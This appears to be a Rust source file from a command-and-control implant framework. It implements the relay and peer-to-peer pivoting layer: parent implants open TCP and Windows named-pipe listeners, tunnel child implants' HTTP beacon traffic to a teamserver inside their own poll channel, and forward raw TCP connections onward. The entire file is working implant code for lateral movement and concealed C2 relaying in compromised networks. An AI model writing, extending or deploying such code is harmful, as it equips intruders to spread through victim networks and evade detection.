//! L3 RELAY and P2P data plane for Rust Workhorse (ported from Go relay.go /
//! p2p.go): child implant HTTP carrier requests travel over the parent's
//! authenticated poll channel as RelayMessage frames, plus the parent-side
//! TCP port-forward hub used by `linux.p2p_listen`.

use std::collections::{HashMap, VecDeque};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use prost::Message;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::oneshot;

use crate::pb;
use crate::pipe::{PipeAcceptor, PipeStream};
use crate::wire;

const RELAY_MAX_HTTP_BODY: usize = 2 << 20;
const MAX_RELAY_OUTBOUND_BYTES: usize = 4 << 20;

/// Splits "host:port" / "[v6]:port" like Go net.SplitHostPort. Empty host is
/// allowed (":8080").
pub fn split_host_port(addr: &str) -> Option<(String, String)> {
    let s = addr.trim();
    if s.is_empty() {
        return None;
    }
    if let Some(rest) = s.strip_prefix('[') {
        let idx = rest.find(']')?;
        let host = &rest[..idx];
        let after = &rest[idx + 1..];
        let port = after.strip_prefix(':')?;
        if port.is_empty() || !port.chars().all(|c| c.is_ascii_digit()) {
            return None;
        }
        return Some((host.to_string(), port.to_string()));
    }
    let idx = s.rfind(':')?;
    let host = &s[..idx];
    let port = &s[idx + 1..];
    if host.contains(':') || port.is_empty() || !port.chars().all(|c| c.is_ascii_digit()) {
        return None;
    }
    Some((host.to_string(), port.to_string()))
}

fn bind_addr(addr: &str) -> String {
    match split_host_port(addr) {
        Some((host, port)) if host.is_empty() => format!("0.0.0.0:{port}"),
        _ => addr.trim().to_string(),
    }
}

fn bind_tcp(listen_addr: &str) -> Result<(Arc<TcpListener>, String), String> {
    let bind = bind_addr(listen_addr);
    let std_ln = std::net::TcpListener::bind(&bind).map_err(|e| e.to_string())?;
    std_ln.set_nonblocking(true).map_err(|e| e.to_string())?;
    let local = std_ln.local_addr().map(|a| a.to_string()).unwrap_or_else(|_| bind.clone());
    let ln = TcpListener::from_std(std_ln).map_err(|e| e.to_string())?;
    Ok((Arc::new(ln), local))
}

struct RelayOut {
    frames: VecDeque<pb::Frame>,
    bytes: usize,
    seq: u64,
    next_req: u64,
}

enum RelayListener {
    Tcp(tokio::task::AbortHandle),
    Pipe(Arc<PipeAcceptor>),
}

pub struct RelayManager {
    out: Mutex<RelayOut>,
    pending: Mutex<HashMap<u64, oneshot::Sender<pb::RelayHttpResponse>>>,
    listeners: Mutex<HashMap<String, RelayListener>>,
    p2p_listeners: Mutex<HashMap<String, Arc<TcpListener>>>,
}

pub fn global() -> &'static Arc<RelayManager> {
    static GLOBAL: std::sync::OnceLock<Arc<RelayManager>> = std::sync::OnceLock::new();
    GLOBAL.get_or_init(|| Arc::new(RelayManager::new()))
}

impl Default for RelayManager {
    fn default() -> Self {
        Self::new()
    }
}

impl RelayManager {
    pub fn new() -> Self {
        Self {
            out: Mutex::new(RelayOut { frames: VecDeque::new(), bytes: 0, seq: 0, next_req: 0 }),
            pending: Mutex::new(HashMap::new()),
            listeners: Mutex::new(HashMap::new()),
            p2p_listeners: Mutex::new(HashMap::new()),
        }
    }

    /// Starts a raw TCP forwarder on the parent implant (`linux.p2p_listen`
    /// transport=tcp): accepted connections are relayed byte-for-byte to
    /// `target` (never parsed or decrypted).
    pub fn start_p2p_tcp(&self, listen_addr: &str, target: &str) -> Result<String, String> {
        if split_host_port(listen_addr).is_none() {
            return Err(format!("bad listen address: {listen_addr}"));
        }
        if split_host_port(target).is_none() {
            return Err(format!("bad target address: {target}"));
        }
        {
            let listeners = self.p2p_listeners.lock().unwrap();
            if listeners.contains_key(listen_addr.trim()) {
                return Err(format!("p2p listener already exists on {listen_addr}"));
            }
        }
        let (ln, local) = match bind_tcp(listen_addr) {
            Ok(v) => v,
            Err(e) => return Err(e),
        };
        let mut listeners = self.p2p_listeners.lock().unwrap();
        if listeners.contains_key(listen_addr.trim()) {
            return Err(format!("p2p listener already exists on {listen_addr}"));
        }
        listeners.insert(listen_addr.trim().to_string(), ln.clone());
        let target = target.trim().to_string();
        tokio::spawn(async move {
            loop {
                match ln.accept().await {
                    Ok((client, _)) => {
                        crate::wake::notify();
                        let target = target.clone();
                        tokio::spawn(async move {
                            relay_tcp_conn(client, target).await;
                        });
                    }
                    Err(_) => return,
                }
            }
        });
        Ok(local)
    }

    /// Starts the L3 RELAY HTTP listener: accepted local HTTP connections
    /// (child implants configured with http://127.0.0.1:<port>) are carried
    /// over RelayMessage frames through the parent's poll channel.
    pub fn start_tcp(self: &Arc<Self>, listen_addr: &str) -> Result<String, String> {
        if split_host_port(listen_addr).is_none() {
            return Err(format!("bad relay listen address: {listen_addr}"));
        }
        {
            let listeners = self.listeners.lock().unwrap();
            if listeners.contains_key(listen_addr) {
                return Err(format!("relay listener already exists on {listen_addr}"));
            }
        }
        let (ln, local) = bind_tcp(listen_addr)?;
        let key = listen_addr.to_string();
        let mgr = self.clone();
        let handle = tokio::spawn(async move {
            mgr.accept_relay_tcp_loop(ln).await;
        });
        let mut listeners = self.listeners.lock().unwrap();
        if listeners.contains_key(&key) {
            handle.abort();
            return Err(format!("relay listener already exists on {listen_addr}"));
        }
        listeners.insert(key, RelayListener::Tcp(handle.abort_handle()));
        Ok(local)
    }

    /// Starts a Windows named pipe relay listener (SMB pipe P2P transport).
    pub fn start_smb(self: &Arc<Self>, name: &str) -> Result<String, String> {
        let (acceptor, actual) = PipeAcceptor::new(name)?;
        {
            let listeners = self.listeners.lock().unwrap();
            if listeners.contains_key(&actual) {
                return Err(format!("relay pipe listener already exists on {actual}"));
            }
        }
        let acceptor = Arc::new(acceptor);
        let mut listeners = self.listeners.lock().unwrap();
        if listeners.contains_key(&actual) {
            return Err(format!("relay pipe listener already exists on {actual}"));
        }
        listeners.insert(actual.clone(), RelayListener::Pipe(acceptor.clone()));
        drop(listeners);
        let mgr = self.clone();
        let handle = tokio::runtime::Handle::current();
        std::thread::spawn(move || loop {
            match acceptor.accept() {
                Ok(stream) => {
                    let mgr2 = mgr.clone();
                    let h = handle.clone();
                    std::thread::spawn(move || {
                        mgr2.handle_pipe_conn(stream, h);
                    });
                }
                Err(_) => return,
            }
        });
        Ok(actual)
    }

    async fn accept_relay_tcp_loop(self: Arc<Self>, ln: Arc<TcpListener>) {
        loop {
            match ln.accept().await {
                Ok((conn, _)) => {
                    let mgr = self.clone();
                    tokio::spawn(async move {
                        mgr.handle_tcp_conn(conn).await;
                    });
                }
                Err(_) => return,
            }
        }
    }

    async fn handle_tcp_conn(self: Arc<Self>, mut conn: TcpStream) {
        let mut buf: Vec<u8> = Vec::new();
        let mut tmp = [0u8; 16 * 1024];
        loop {
            match parse_request(&buf) {
                Ok(Some((req, used))) => {
                    buf.drain(..used);
                    let resp = match self
                        .round_trip(req.method.clone(), req.path.clone(), req.headers.clone(), req.body.clone())
                        .await
                    {
                        Ok(r) => r,
                        Err(e) => {
                            let _ = conn
                                .write_all(&simple_response(502, &format!("relay failed: {e}"), true, true))
                                .await;
                            return;
                        }
                    };
                    let bytes = encode_http_response(&resp, req.close_conn);
                    if conn.write_all(&bytes).await.is_err() {
                        return;
                    }
                    if req.close_conn {
                        return;
                    }
                }
                Ok(None) => match conn.read(&mut tmp).await {
                    Ok(0) | Err(_) => return,
                    Ok(n) => buf.extend_from_slice(&tmp[..n]),
                },
                Err(ParseErr::TooLarge) => {
                    let _ = conn
                        .write_all(&simple_response(413, "relay body too large", true, true))
                        .await;
                    return;
                }
                Err(ParseErr::Bad(_)) => return,
            }
        }
    }

    fn handle_pipe_conn(self: Arc<Self>, stream: PipeStream, handle: tokio::runtime::Handle) {
        let mut buf: Vec<u8> = Vec::new();
        let mut tmp = [0u8; 16 * 1024];
        loop {
            match parse_request(&buf) {
                Ok(Some((req, used))) => {
                    buf.drain(..used);
                    let resp = match handle.block_on(self.round_trip(
                        req.method.clone(),
                        req.path.clone(),
                        req.headers.clone(),
                        req.body.clone(),
                    )) {
                        Ok(r) => r,
                        Err(e) => {
                            let _ = stream.write(&simple_response(
                                502,
                                &format!("relay failed: {e}"),
                                true,
                                true,
                            ));
                            break;
                        }
                    };
                    let bytes = encode_http_response(&resp, req.close_conn);
                    if stream.write(&bytes).is_err() {
                        break;
                    }
                    if req.close_conn {
                        break;
                    }
                }
                Ok(None) => match stream.read(&mut tmp) {
                    Ok(0) | Err(_) => break,
                    Ok(n) => buf.extend_from_slice(&tmp[..n]),
                },
                Err(ParseErr::TooLarge) => {
                    let _ = stream.write(&simple_response(413, "relay body too large", true, true));
                    break;
                }
                Err(ParseErr::Bad(_)) => break,
            }
        }
        stream.close();
    }

    async fn round_trip(
        &self,
        method: String,
        path: String,
        headers: Vec<(String, String)>,
        body: Vec<u8>,
    ) -> Result<pb::RelayHttpResponse, String> {
        let (tx, rx) = oneshot::channel();
        let req_id;
        {
            let mut out = self.out.lock().unwrap();
            if out.bytes + body.len() + path.len() + 512 > MAX_RELAY_OUTBOUND_BYTES {
                return Err("relay outbound queue full".into());
            }
            out.next_req += 1;
            req_id = out.next_req;
            let req = pb::RelayHttpRequest {
                request_id: req_id,
                method,
                path,
                headers: headers.into_iter().collect(),
                body,
            };
            let msg = pb::RelayMessage { body: Some(pb::relay_message::Body::Request(req)) };
            let payload = msg.encode_to_vec();
            out.seq += 1;
            let header = pb::FrameHeader {
                version: wire::FRAME_VERSION,
                r#type: pb::FrameType::Relay as i32,
                priority: pb::FramePriority::Pivot as i32,
                stream_id: req_id,
                sequence: out.seq,
                task_id: String::new(),
                trace: None,
                payload_size: payload.len() as u32,
                flags: 0,
            };
            out.bytes += payload.len();
            out.frames.push_back(pb::Frame { header: Some(header), payload });
            self.pending.lock().unwrap().insert(req_id, tx);
        }
        crate::wake::notify();
        match tokio::time::timeout(Duration::from_secs(30), rx).await {
            Ok(Ok(resp)) => Ok(resp),
            Ok(Err(_)) => Err("relay response channel closed".into()),
            Err(_) => {
                self.pending.lock().unwrap().remove(&req_id);
                Err("relay response timed out".into())
            }
        }
    }

    /// Routes a Teamserver RELAY response frame back to the waiting local
    /// child HTTP connection.
    pub fn handle_frame(&self, frame: pb::Frame) {
        let Ok(msg) = pb::RelayMessage::decode(frame.payload.as_slice()) else {
            eprintln!("bad relay frame");
            return;
        };
        let Some(pb::relay_message::Body::Response(resp)) = msg.body else { return };
        let tx = self.pending.lock().unwrap().remove(&resp.request_id);
        if let Some(tx) = tx {
            let _ = tx.send(resp);
        }
    }

    pub fn drain_outbound(&self, max_frames: usize, max_bytes: usize) -> Vec<pb::Frame> {
        let max_frames = if max_frames == 0 { 32 } else { max_frames };
        let max_bytes = if max_bytes == 0 { 256 << 10 } else { max_bytes };
        let mut out = self.out.lock().unwrap();
        let mut frames = Vec::new();
        let mut bytes = 0usize;
        while frames.len() < max_frames {
            let Some(front) = out.frames.front() else { break };
            let len = front.payload.len();
            if bytes > 0 && bytes + len > max_bytes {
                break;
            }
            let Some(f) = out.frames.pop_front() else { break };
            bytes += len;
            frames.push(f);
        }
        out.bytes = out.bytes.saturating_sub(bytes);
        frames
    }

    pub fn busy(&self) -> bool {
        !self.out.lock().unwrap().frames.is_empty() || !self.pending.lock().unwrap().is_empty()
    }

    /// Tears down relay listeners, clears queued frames and fails pending
    /// roundtrips so transport resets do not leave child HTTP requests hanging.
    pub fn close_all(&self) {
        let listeners: Vec<RelayListener> = {
            let mut map = self.listeners.lock().unwrap();
            map.drain().map(|(_, l)| l).collect()
        };
        for l in listeners {
            match l {
                RelayListener::Tcp(h) => h.abort(),
                RelayListener::Pipe(p) => p.close(),
            }
        }
        let pending: Vec<oneshot::Sender<pb::RelayHttpResponse>> = {
            let mut map = self.pending.lock().unwrap();
            map.drain().map(|(_, tx)| tx).collect()
        };
        {
            let mut out = self.out.lock().unwrap();
            out.frames.clear();
            out.bytes = 0;
        }
        for tx in pending {
            let _ = tx.send(pb::RelayHttpResponse {
                request_id: 0,
                status_code: 503,
                headers: HashMap::new(),
                body: Vec::new(),
                error: "relay transport reset".into(),
            });
        }
    }
}

async fn relay_tcp_conn(client: TcpStream, target: String) {
    let upstream = match tokio::time::timeout(Duration::from_secs(10), TcpStream::connect(&target)).await {
        Ok(Ok(s)) => s,
        _ => return,
    };
    let (mut cr, mut cw) = tokio::io::split(client);
    let (mut ur, mut uw) = tokio::io::split(upstream);
    let mut t1 = tokio::spawn(async move {
        let _ = tokio::io::copy(&mut cr, &mut uw).await;
        let _ = uw.shutdown().await;
    });
    let mut t2 = tokio::spawn(async move {
        let _ = tokio::io::copy(&mut ur, &mut cw).await;
        let _ = cw.shutdown().await;
    });
    tokio::select! {
        _ = &mut t1 => {
            let _ = tokio::time::timeout(Duration::from_secs(120), &mut t2).await;
            t2.abort();
        }
        _ = &mut t2 => {
            let _ = tokio::time::timeout(Duration::from_secs(120), &mut t1).await;
            t1.abort();
        }
    }
}

// ---------------------------------------------------------------------------
// Minimal HTTP/1.x request parsing for relayed child carriers
// ---------------------------------------------------------------------------

struct ParsedRequest {
    method: String,
    path: String,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
    close_conn: bool,
}

#[allow(dead_code)]
enum ParseErr {
    TooLarge,
    Bad(String),
}

fn find_subslice(hay: &[u8], needle: &[u8]) -> Option<usize> {
    hay.windows(needle.len()).position(|w| w == needle)
}

fn parse_request(buf: &[u8]) -> Result<Option<(ParsedRequest, usize)>, ParseErr> {
    let Some(pos) = find_subslice(buf, b"\r\n\r\n") else {
        if buf.len() > 64 * 1024 {
            return Err(ParseErr::Bad("request headers too large".into()));
        }
        return Ok(None);
    };
    let head_end = pos + 4;
    let head = std::str::from_utf8(&buf[..pos]).map_err(|_| ParseErr::Bad("non-utf8 head".into()))?;
    let mut lines = head.split("\r\n");
    let request_line = lines.next().unwrap_or("");
    let mut parts = request_line.split_whitespace();
    let method = parts.next().unwrap_or("").to_string();
    let target = parts.next().unwrap_or("").to_string();
    let version = parts.next().unwrap_or("HTTP/1.1");
    if method.is_empty() || target.is_empty() {
        return Err(ParseErr::Bad("bad request line".into()));
    }
    let path = if let Some(rest) = target
        .strip_prefix("http://")
        .or_else(|| target.strip_prefix("https://"))
    {
        match rest.find('/') {
            Some(i) => rest[i..].to_string(),
            None => "/".to_string(),
        }
    } else {
        target
    };
    let mut headers: Vec<(String, String)> = Vec::new();
    let mut content_length: usize = 0;
    let mut close_conn = version.eq_ignore_ascii_case("HTTP/1.0");
    for line in lines {
        let Some((k, v)) = line.split_once(':') else { continue };
        let key = k.trim();
        let val = v.trim();
        if key.is_empty() {
            continue;
        }
        if key.eq_ignore_ascii_case("content-length") {
            content_length = val
                .parse::<usize>()
                .map_err(|_| ParseErr::Bad("bad content-length".into()))?;
            continue;
        }
        if key.eq_ignore_ascii_case("transfer-encoding") {
            return Err(ParseErr::Bad("chunked request body unsupported".into()));
        }
        if key.eq_ignore_ascii_case("connection") {
            if val
                .to_ascii_lowercase()
                .split(',')
                .any(|t| t.trim() == "close")
            {
                close_conn = true;
            }
            continue;
        }
        if let Some(existing) = headers.iter_mut().find(|(hk, _)| hk.eq_ignore_ascii_case(key)) {
            existing.1.push_str(", ");
            existing.1.push_str(val);
        } else {
            headers.push((key.to_string(), val.to_string()));
        }
    }
    if content_length > RELAY_MAX_HTTP_BODY {
        return Err(ParseErr::TooLarge);
    }
    let total = head_end + content_length;
    if buf.len() < total {
        return Ok(None);
    }
    let body = buf[head_end..total].to_vec();
    Ok(Some((
        ParsedRequest { method, path, headers, body, close_conn },
        total,
    )))
}

fn reason_phrase(status: u16) -> &'static str {
    match status {
        200 => "OK",
        201 => "Created",
        204 => "No Content",
        301 => "Moved Permanently",
        302 => "Found",
        400 => "Bad Request",
        401 => "Unauthorized",
        403 => "Forbidden",
        404 => "Not Found",
        405 => "Method Not Allowed",
        413 => "Request Entity Too Large",
        500 => "Internal Server Error",
        502 => "Bad Gateway",
        503 => "Service Unavailable",
        _ => "Status",
    }
}

fn encode_http_response(resp: &pb::RelayHttpResponse, close_conn: bool) -> Vec<u8> {
    let status = if resp.status_code <= 0 { 502 } else { resp.status_code as u16 };
    let mut out = format!("HTTP/1.1 {status} {}\r\n", reason_phrase(status));
    for (k, v) in &resp.headers {
        if k.eq_ignore_ascii_case("content-length")
            || k.eq_ignore_ascii_case("transfer-encoding")
            || k.eq_ignore_ascii_case("connection")
        {
            continue;
        }
        out.push_str(&format!("{k}: {v}\r\n"));
    }
    out.push_str(&format!("Content-Length: {}\r\n", resp.body.len()));
    if close_conn {
        out.push_str("Connection: close\r\n\r\n");
    } else {
        out.push_str("Connection: keep-alive\r\n\r\n");
    }
    let mut bytes = out.into_bytes();
    bytes.extend_from_slice(&resp.body);
    bytes
}

fn simple_response(status: u16, msg: &str, close_conn: bool, _zero_req: bool) -> Vec<u8> {
    let body = msg.as_bytes();
    let mut out = format!(
        "HTTP/1.1 {status} {}\r\nContent-Type: text/plain; charset=utf-8\r\nContent-Length: {}\r\n",
        reason_phrase(status),
        body.len()
    );
    if close_conn {
        out.push_str("Connection: close\r\n\r\n");
    } else {
        out.push_str("Connection: keep-alive\r\n\r\n");
    }
    let mut bytes = out.into_bytes();
    bytes.extend_from_slice(body);
    bytes
}
